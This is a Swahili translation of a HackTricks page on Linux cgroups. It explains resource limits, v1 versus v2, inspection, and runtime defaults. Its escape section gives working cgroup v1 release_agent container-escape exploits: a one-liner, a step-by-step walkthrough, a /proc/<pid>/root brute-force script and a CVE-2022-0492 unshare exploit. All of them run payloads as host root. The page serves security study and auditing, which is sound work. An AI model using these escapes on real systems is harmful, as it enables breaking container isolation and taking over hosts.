# <span class="translation-source-anchor" id="cgroups"></span>vikundi vya udhibiti

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Linux **vikundi vya udhibiti** ni utaratibu wa kernel unaotumika kukusanya michakato pamoja kwa ajili ya uhasibu, kuweka vikomo, kupanga vipaumbele na kutekeleza sera. Ikiwa nafasi za majina zinahusu hasa kutenganisha mwonekano wa rasilimali, cgroups zinahusu hasa kudhibiti **kiasi gani** cha rasilimali hizo ambacho kikundi cha michakato kinaweza kutumia na, katika baadhi ya hali, **aina zipi za rasilimali** ambacho kinaweza kuingiliana nazo kabisa. Kontena hutegemea cgroups kila mara, hata mtumiaji asipoziangalia moja kwa moja, kwa sababu karibu kila mfumo wa kisasa wa uendeshaji unahitaji njia ya kuiambia kernel, "michakato hii ni ya mzigo huu wa kazi, na hii ndiyo kanuni ya rasilimali inayotumika kwake".

Hii ndiyo sababu injini za kontena huweka kila kontena jipya katika mti wake mdogo wa cgroup. Mara tu mti wa michakato unapokuwa humo, mfumo wa uendeshaji unaweza kuweka kikomo cha kumbukumbu, kupunguza idadi ya PID, kupima uzito wa matumizi ya CPU, kudhibiti I/O na kuzuia ufikiaji wa vifaa. Katika mazingira ya uzalishaji, hili ni muhimu kwa usalama wa matumizi ya pamoja na kwa utaratibu mzuri wa uendeshaji. Kontena lisilo na vidhibiti madhubuti vya rasilimali linaweza kumaliza kumbukumbu, kujaza mfumo kwa michakato, au kumiliki CPU na I/O kwa namna inayofanya seva pangishi au mizigo ya kazi iliyo jirani isiwe thabiti.

Kwa mtazamo wa usalama, cgroups ni muhimu kwa njia mbili tofauti. Kwanza, vikomo vya rasilimali visivyowekwa au vilivyowekwa vibaya hurahisisha mashambulizi ya kunyima huduma. Pili, baadhi ya vipengele vya cgroup, hasa katika usanidi wa zamani wa **cgroup v1** , vimewahi kutengeneza mbinu zenye nguvu za kutoroka kontena vilipoweza kuandikwa kutoka ndani ya kontena.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 dhidi ya v2

Kuna miundo miwili mikuu ya cgroup inayotumika. **cgroup v1** hutoa safu nyingi za vidhibiti, na makala za zamani kuhusu unyonyaji wa udhaifu mara nyingi huzungumzia semantiki zisizo za kawaida na wakati mwingine zenye nguvu kupita kiasi zinazopatikana humo. **cgroup v2** huanzisha safu iliyounganishwa zaidi na kwa jumla tabia iliyo safi zaidi. Usambazaji wa kisasa unazidi kupendelea cgroup v2, lakini bado kuna mazingira mchanganyiko au ya zamani, kwa hiyo miundo yote miwili bado ni muhimu wakati wa kukagua mifumo halisi.

Tofauti hii ni muhimu kwa sababu baadhi ya visa maarufu zaidi vya kutoroka kontena, kama vile matumizi mabaya ya **`release_agent`** katika cgroup v1, vinahusiana hasa na tabia ya zamani ya cgroup. Msomaji anayeona unyonyaji wa udhaifu wa cgroup kwenye blogu kisha kuutumia bila kufikiri kwenye mfumo wa kisasa unaotumia cgroup v2 pekee, huenda asielewe ni nini hasa kinachowezekana kwenye mfumo lengwa.

## <span class="translation-source-anchor" id="inspection"></span>Ukaguzi

Njia ya haraka zaidi ya kuona mahali shell yako ya sasa ilipo ni:

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

Faili ya `/proc/self/cgroup` huonyesha njia za cgroup zinazohusishwa na mchakato wa sasa. Kwenye seva pangishi ya kisasa ya cgroup v2, mara nyingi utaona ingizo lililounganishwa. Kwenye seva pangishi za zamani au mseto, unaweza kuona njia nyingi za vidhibiti vya v1. Baada ya kujua njia hiyo, unaweza kukagua faili husika zilizo chini ya `/sys/fs/cgroup` ili kuona vikomo na matumizi ya sasa.

Kwenye seva pangishi ya cgroup v2, amri zifuatazo ni muhimu:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

Faili hizi huonyesha vidhibiti vilivyopo na vile vilivyokabidhiwa kwa cgroup za watoto. Muundo huu wa ukabidhi ni muhimu katika mazingira yasiyo ya root na yanayosimamiwa na systemd, ambamo runtime inaweza kudhibiti tu sehemu ya utendaji wa cgroup ambayo safu ya mzazi imekabidhi kwa kweli.

## <span class="translation-source-anchor" id="maabara"></span><span class="translation-source-anchor" id="lab"></span>Jaribio la maabara

Njia moja ya kuona cgroup zikifanya kazi ni kuendesha kontena lenye kikomo cha kumbukumbu:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

Unaweza pia kujaribu kontena lenye kikomo cha PID:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

Mifano hii ni muhimu kwa sababu husaidia kuhusisha alama ya runtime na kiolesura cha faili za kernel. Runtime hailazimishi sheria hiyo kwa uchawi; huandika mipangilio husika ya cgroup kisha kuiachia kernel ilazimishe sheria hiyo kwa mti wa michakato.

## <span class="translation-source-anchor" id="runtime-usage"></span>Matumizi ya runtime

Docker, Podman, containerd na CRI-O zote hutegemea cgroup kama sehemu ya utendakazi wa kawaida. Kwa kawaida, tofauti hazihusu iwapo zinatumia cgroup, bali **chaguo-msingi wanazochagua**, **jinsi zinavyoshirikiana na systemd**, **jinsi ukabidhi usio wa root unavyofanya kazi**, na **ni kiasi gani cha usanidi kinachodhibitiwa katika kiwango cha injini dhidi ya kiwango cha uratibu**.

Katika Kubernetes, maombi na vikomo vya rasilimali hatimaye huwa usanidi wa cgroup kwenye nodi. Njia kutoka YAML ya Pod hadi utekelezaji wa kernel hupitia kubelet, runtime ya CRI na runtime ya OCI, lakini cgroup bado ndizo utaratibu wa kernel unaotekeleza sheria hiyo hatimaye. Katika mazingira ya Incus/LXC, cgroup pia hutumika sana, hasa kwa sababu kontena za mfumo mara nyingi huonyesha mti mpana zaidi wa michakato na matarajio ya kiutendaji yanayofanana zaidi na mashine pepe.

## <span class="translation-source-anchor" id="mipangilio-isiyo-sahihi-na-breakouts"></span><span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>Mipangilio Isiyo Sahihi na Kukwepa Ulinzi

Suala la kawaida la usalama wa cgroup linahusu utaratibu wa **`release_agent` unaoweza kuandikwa katika cgroup v1** . Katika muundo huo, ikiwa mshambuliaji angeweza kuandika kwenye faili sahihi za cgroup, kuwezesha `notify_on_release`, na kudhibiti njia iliyohifadhiwa katika `release_agent`, kernel ingeweza kuishia kutekeleza njia iliyochaguliwa na mshambuliaji katika nafasi za majina za awali kwenye seva pangishi, cgroup ilipokuwa tupu. Ndiyo maana makala za zamani za kiufundi huzingatia sana uwezekano wa kuandika vidhibiti vya cgroup, chaguo za kupachika na masharti ya nafasi za majina/uwezo.

Hata kama `release_agent` haipatikani, makosa ya cgroup bado ni muhimu. Ufikiaji mpana kupita kiasi wa vifaa unaweza kufanya vifaa vya seva pangishi vifikiwe kutoka ndani ya kontena. Kutokuwepo kwa vikomo vya kumbukumbu na PID kunaweza kubadili utekelezaji rahisi wa msimbo na kuwa DoS ya seva pangishi. Ukabidhi dhaifu wa cgroup katika hali zisizo za root unaweza pia kuwapotosha watetezi na kuwafanya waamini kuwa kizuizi kipo, ilhali runtime haikuweza kamwe kukitumia.

### <span class="translation-source-anchor" id="release_agent-background"></span>Usuli wa `release_agent`

Mbinu ya `release_agent` inatumika tu kwa **cgroup v1**. Wazo la msingi ni kwamba mchakato wa mwisho katika cgroup unapoisha na `notify_on_release=1` ikiwa imewekwa, kernel huendesha programu ambayo njia yake imehifadhiwa katika `release_agent`. Utekelezaji huo hufanyika katika **nafasi za majina za awali kwenye seva pangishi**, jambo linalofanya `release_agent` inayoweza kuandikwa kuwa njia ya kutoroka kutoka kwenye kontena.

Ili mbinu hii ifanye kazi, kwa kawaida mshambulizi anahitaji:

- hierarkia ya **cgroup v1** inayoweza kuandikiwa
- uwezo wa kuunda au kutumia cgroup tanzu
- uwezo wa kuweka `notify_on_release`
- uwezo wa kuandika njia kwenye `release_agent`
- njia inayotatua hadi faili inayoweza kutekelezwa kwa mtazamo wa mfumo mwenyeji

### <span class="translation-source-anchor" id="classic-poc"></span>PoC ya Kawaida

PoC ya kihistoria ya mstari mmoja ni:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

PoC hii huandika njia ya payload kwenye `release_agent`, huwasha uachiliwaji wa cgroup, kisha husoma faili ya matokeo iliyozalishwa kwenye mfumo mwenyeji.

### <span class="translation-source-anchor" id="maelezo-ya-hatua-kwa-hatua"></span><span class="translation-source-anchor" id="readable-walk-through"></span>Mwongozo Rahisi Kueleweka

Wazo hilohilo ni rahisi kuelewa zaidi likigawanywa katika hatua.<sup>[[1]](#references)</sup>

1. Unda na uandae cgroup inayoweza kuandikiwa:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. Tambua njia ya mfumo mwenyeji inayolingana na mfumo wa faili wa kontena:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. Weka payload itakayoonekana kupitia njia ya mfumo mwenyeji:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. Washa utekelezaji kwa kufanya cgroup iwe tupu:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

Matokeo yake ni utekelezaji wa payload kwenye mfumo mwenyeji kwa kutumia ruhusa za root za mfumo huo. Katika matumizi halisi ya unyonyaji, payload kwa kawaida huandika faili ya uthibitisho, huwasha ganda la mbali, au hubadilisha hali ya mfumo mwenyeji.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>Toleo la Njia Husiani kwa Kutumia `/proc/<pid>/root`

Katika baadhi ya mazingira, njia ya mfumo mwenyeji inayoelekea kwenye mfumo wa faili wa kontena haijulikani wazi au imefichwa na kiendeshi cha hifadhi. Katika hali hiyo, njia ya payload inaweza kuonyeshwa kupitia `/proc/<pid>/root/...`, ambapo `<pid>` ni PID ya mfumo mwenyeji ya mchakato ndani ya kontena la sasa. Huo ndio msingi wa toleo la kulazimisha majaribio ya njia husiani:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

Ujanja muhimu hapa si kulazimisha majaribio yenyewe, bali umbo la njia: `/proc/<pid>/root/...` huwezesha kernel kutatua faili iliyo ndani ya mfumo wa faili wa kontena kutoka kwenye namespace ya mfumo mwenyeji, hata wakati njia ya moja kwa moja ya hifadhi ya mfumo mwenyeji haijulikani mapema.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>Toleo la CVE-2022-0492

Mnamo 2022, CVE-2022-0492 ilionyesha kuwa uandishi kwenye `release_agent` katika cgroup v1 haukukagua ipasavyo `CAP_SYS_ADMIN` katika namespace ya mtumiaji **ya awali** . Hili lilifanya mbinu hii iwe rahisi zaidi kutekelezeka kwenye kernel zilizo hatarini, kwa sababu mchakato wa kontena ulioweza kupachika hierarkia ya cgroup ungeweza kuandika `release_agent` bila kuwa tayari na mapendeleo katika namespace ya mtumiaji ya mfumo mwenyeji.<sup>[[3]](#references)</sup>

Unyonyaji mdogo:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

Kwenye kernel iliyo hatarini, seva pangishi hutekeleza `/proc/self/exe` ikiwa na mapendeleo ya root ya seva pangishi.

Kwa matumizi mabaya ya vitendo, anza kwa kuangalia ikiwa mazingira bado yanaonyesha njia za cgroup-v1 zinazoweza kuandikwa au ufikiaji hatari wa vifaa:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

Ikiwa `release_agent` ipo na inaweza kuandikwa, tayari uko katika eneo la mifumo ya zamani ya kutoroka:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

Ikiwa njia ya cgroup yenyewe haitoi njia ya kutoroka, matumizi yanayofuata ya vitendo mara nyingi ni kunyima huduma au kufanya uchunguzi wa mazingira:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

Amri hizi hukujulisha haraka ikiwa mzigo wa kazi unaweza kuzalisha michakato mingi kupita kiasi, kutumia kumbukumbu kwa fujo, au kutumia vibaya kiolesura cha zamani cha cgroup kinachoweza kuandikwa.

## <span class="translation-source-anchor" id="checks"></span>Ukaguzi

Unapokagua lengwa, madhumuni ya ukaguzi wa cgroup ni kubaini ni modeli gani ya cgroup inayotumika, ikiwa kontena linaona njia za vidhibiti zinazoweza kuandikwa, na ikiwa mbinu za zamani za kutoroka kama vile `release_agent` zina umuhimu wowote.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

Mambo ya kuzingatia hapa:

- Ikiwa `mount | grep cgroup` inaonyesha **cgroup v1**, makala za zamani kuhusu kutoroka zinakuwa na umuhimu zaidi.
- Ikiwa `release_agent` ipo na inaweza kufikiwa, inafaa kuchunguzwa kwa kina mara moja.
- Ikiwa daraja la cgroup linaloonekana linaweza kuandikwa na kontena pia lina uwezo mkubwa, mazingira hayo yanahitaji ukaguzi wa karibu zaidi.

Ukigundua **cgroup v1**, vipandikizi vya vidhibiti vinavyoweza kuandikwa, na kontena ambalo pia lina uwezo mkubwa au ulinzi dhaifu wa seccomp/AppArmor, mchanganyiko huo unahitaji kuzingatiwa kwa makini. Mara nyingi cgroups huchukuliwa kama mada isiyosisimua ya usimamizi wa rasilimali, lakini kihistoria zimekuwa sehemu ya baadhi ya minyororo yenye mafunzo muhimu zaidi ya kutoroka kutoka kwenye kontena, hasa kwa sababu mpaka kati ya "udhibiti wa rasilimali" na "ushawishi kwa seva pangishi" haukuwa wazi kila wakati kama watu walivyodhani.

## <span class="translation-source-anchor" id="default-za-runtime"></span><span class="translation-source-anchor" id="runtime-defaults"></span>Mipangilio Chaguomsingi ya Mazingira ya Uendeshaji

| Mazingira ya uendeshaji / mfumo | Hali chaguomsingi | Tabia chaguomsingi | Njia za kawaida za kudhoofisha mwenyewe |
| --- | --- | --- | --- |
| Docker Engine | Huwashwa kwa chaguomsingi | Kontena huwekwa kwenye cgroups kiotomatiki; vikomo vya rasilimali ni vya hiari isipokuwa viwekwe kwa kutumia alama za amri | kuacha kuweka `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight`; `--device`; `--privileged` |
| Podman | Huwashwa kwa chaguomsingi | `--cgroups=enabled` ndiyo chaguomsingi; mipangilio chaguomsingi ya nafasi za majina za cgroup hutofautiana kulingana na toleo la cgroup (`private` kwenye cgroup v2, `host` kwenye baadhi ya usanidi wa cgroup v1) | `--cgroups=disabled`, `--cgroupns=host`, ufikiaji wa vifaa usio na vizuizi vikali, `--privileged` |
| Kubernetes | Huwashwa kupitia runtime kwa chaguomsingi | Pods na kontena huwekwa katika cgroups na runtime ya nodi; udhibiti wa kina wa rasilimali hutegemea `resources.requests` / `resources.limits` | kutoweka kwa maombi/vikomo vya rasilimali, ufikiaji wa vifaa wenye upendeleo, usanidi usio sahihi wa runtime katika kiwango cha host |
| containerd / CRI-O | Huwashwa kwa chaguomsingi | cgroups ni sehemu ya usimamizi wa kawaida wa mzunguko wa maisha | usanidi wa moja kwa moja wa runtime unaolegeza vidhibiti vya vifaa au kufichua violesura vya zamani vya cgroup v1 vinavyoweza kuandikwa |

Tofauti muhimu ni kwamba **uwepo wa cgroup** kwa kawaida huwa chaguomsingi, ilhali **vizuizi muhimu vya rasilimali** mara nyingi ni vya hiari isipokuwa visanidiwe waziwazi.

## <span class="translation-source-anchor" id="marejeo"></span><span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuelewa jinsi ya kutoroka kutoka kwenye kontena la Docker](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [Kutoroka kutoka kwenye kontena lenye upendeleo - release_agent ya Control Groups](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Dosari mpya ya Linux CVE-2022-0492 inayoathiri cgroups: Je, kontena zinaweza kutoroka?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)

{{#include ../../../../banners/hacktricks-training.md}}
